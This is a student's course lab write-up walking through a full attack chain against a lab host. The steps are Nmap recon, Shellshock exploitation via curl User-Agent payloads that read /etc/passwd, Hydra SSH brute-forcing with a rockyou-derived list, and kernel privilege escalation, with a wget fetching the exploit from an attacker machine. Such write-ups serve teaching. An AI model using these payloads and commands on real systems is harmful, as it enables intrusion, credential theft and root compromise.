# SEC-335 Week 4: Exploiting Cupcake

## Overview

This week's lab focused on an **end-to-end attack** on the `cupcake.shire.org` target at `10.0.5.23`. The activity involved **active reconnaissance, vulnerability assessment, remote code execution, privilege escalation**, and **password brute-forcing** to gain a foothold and ultimately root access. 

Key tools and techniques covered:

- **Nmap** for scanning and version detection
- **nmaptocsv** for organizing scan results
- **Exploit research** using **Exploit-DB** and **Google**
- **Shellshock vulnerability exploitation**
- **Hydra** for SSH brute force
- **Privilege escalation techniques**
- **File transfers using Python and wget**

---

## Part 1: Active Reconnaissance

The target was **cupcake.shire.org** at `10.0.5.23`. We performed active reconnaissance using **Nmap** to scan the top 100 TCP ports:

```bash
nmap -sC -sV -p- --top-ports 100 10.0.5.23
```

Once we identified open ports, we performed a **version detection scan**:

```bash
nmap -sV -p <open_ports> 10.0.5.23
```

### Findings:

- The target is running **CentOS 7**.
- A **web server** was identified, which hosts a **status application**.
- Two services of interest were identified with specific versions.

#### Deliverables:
✅ **Screenshot of Nmap version detection scan**  
✅ **Report on publicly accessible applications (website available)**  
✅ **Operating system identified: CentOS 7**  

---

## Part 2: Organizing Scan Data

To organize our **Nmap scan results**, we installed `nmaptocsv`:

```bash
sudo apt update
sudo apt install python3-pip
sudo pip install nmaptocsv
```

We then converted our Nmap scan data into a structured CSV format:

```bash
nmap -oX nmap_scan.xml 10.0.5.23
nmaptocsv -i nmap_scan.xml -d "," -f "ip,port,protocol,service,version"
```

We exported this to a **Google Sheet** for further analysis.

#### Deliverables:
✅ **Screenshot of exported Google Sheet with scan data**  

---

## Part 3: Vulnerability Research

Based on our findings, we researched potential vulnerabilities using **Exploit-DB** and Google. The two main vulnerabilities discovered:

1. **Apache Shellshock Vulnerability (CVE-2014-6271)**  
   - Found on the web server.
   - Allows **remote code execution**.

2. **OpenSSH Vulnerabilities**  
   - Older versions of **OpenSSH** are known to have **bruteforce bypass vulnerabilities**.

#### Deliverables:
✅ **List of potential remote vulnerabilities**  

---

## Part 4: Remote Code Execution

We confirmed the vulnerability by **retrieving system information remotely**:

```bash
curl -A "() { :; }; echo; /bin/bash -c 'uname -r'" http://10.0.5.23/cgi-bin/status.cgi
```

This exposed the **running kernel version**.

Next, we retrieved the **/etc/passwd** file:

```bash
curl -A "() { :; }; echo; /bin/bash -c 'cat /etc/passwd'" http://10.0.5.23/cgi-bin/status.cgi
```

We also extracted **network interface information**:

```bash
curl -A "() { :; }; echo; /bin/bash -c 'ifconfig'" http://10.0.5.23/cgi-bin/status.cgi
```

#### Deliverables:
✅ **Kernel version retrieved using `uname -r`**  
✅ **Exposed contents of `/etc/passwd`**  
✅ **Captured CGI script contents**  
✅ **Extracted network configuration (`ifconfig`)**  

---

## Part 5: Gaining a Foothold

### Building a Password List

Using **rockyou.txt**, we generated a list of potential passwords based on `/etc/passwd`:

```bash
zcat /usr/share/wordlists/rockyou.txt.gz | grep -i "<username>" > passwords.txt
```

We successfully created a **28-password list**.

### Brute-Forcing SSH with Hydra

Using **Hydra**, we attempted a brute-force attack against SSH:

```bash
hydra -L userlist.txt -P passwords.txt 10.0.5.23 ssh
```

After successfully logging in, we extracted **user-flag.txt**:

```bash
cat /home/<user>/user-flag.txt
```

#### Deliverables:
✅ **Generated password list from `rockyou.txt`**  
✅ **Screenshot of Hydra brute-force session**  
✅ **Successful SSH login and `user-flag.txt` extracted**  

---

## Part 6: Root Compromise

### Privilege Escalation

After gaining access to the target, we checked **sudo permissions**:

```bash
sudo -l
```

We also searched for **SUID binaries** that could be exploited:

```bash
find / -perm -4000 -type f 2>/dev/null
```

A **privilege escalation exploit** was found for our target kernel, which was then compiled and executed:

```bash
gcc exploit.c -o exploit
./exploit
```

Once we gained **root access**, we extracted the **root flag**:

```bash
id
cat /root/root-flag.txt
```

#### Deliverables:
✅ **Privilege escalation using exploit**  
✅ **Extracted `root-flag.txt`**  

---

## Additional Techniques Used

### File Transfer with Python & wget

To move files between the target and our attack machine, we used **Python's built-in HTTP server**:

```bash
python3 -m http.server 8080
```

On the target machine, we used `wget` to retrieve files:

```bash
wget http://<attacker-ip>:8080/exploit.c
```

### Checking Logged-In Users

To determine other active users on the target system:

```bash
who
w
```

### Cleaning Up

Since this was a **shared target**, we followed best practices:

- **Did not modify or delete flags**.
- **Removed files** after execution:

```bash
rm exploit
```

---

## Reflection

This was an **end-to-end attack simulation**, covering **reconnaissance, exploitation, persistence, and privilege escalation**. Some key takeaways:

- **Shellshock vulnerability** is still widely exploitable on older systems.
- **Brute-force attacks** remain a viable method against weak authentication.
- **Privilege escalation exploits** often target unpatched kernels.
- **Recon is everything** – the more information gathered, the easier the exploit.

### Areas for Further Research:
- Automating enumeration and exploitation.
- Alternative privilege escalation techniques.
- Evading detection in real-world scenarios.

---

## Tech Journal Links

- **[GitHub Wiki Entry](https://github.com/aidan01smith/SEC-335/wiki/Week-4)**
- **How version detection was performed**
- **Using nmaptocsv for scan results**
- **Executing remote code execution**
- **Building a password list & brute-force attacks**
- **Privilege escalation techniques**

---

## Conclusion

This exercise demonstrated the **real-world attack chain**, reinforcing **red team skills** while emphasizing the importance of **patching, monitoring, and securing systems**. Future exercises should focus on **post-exploitation persistence and defense evasion**.
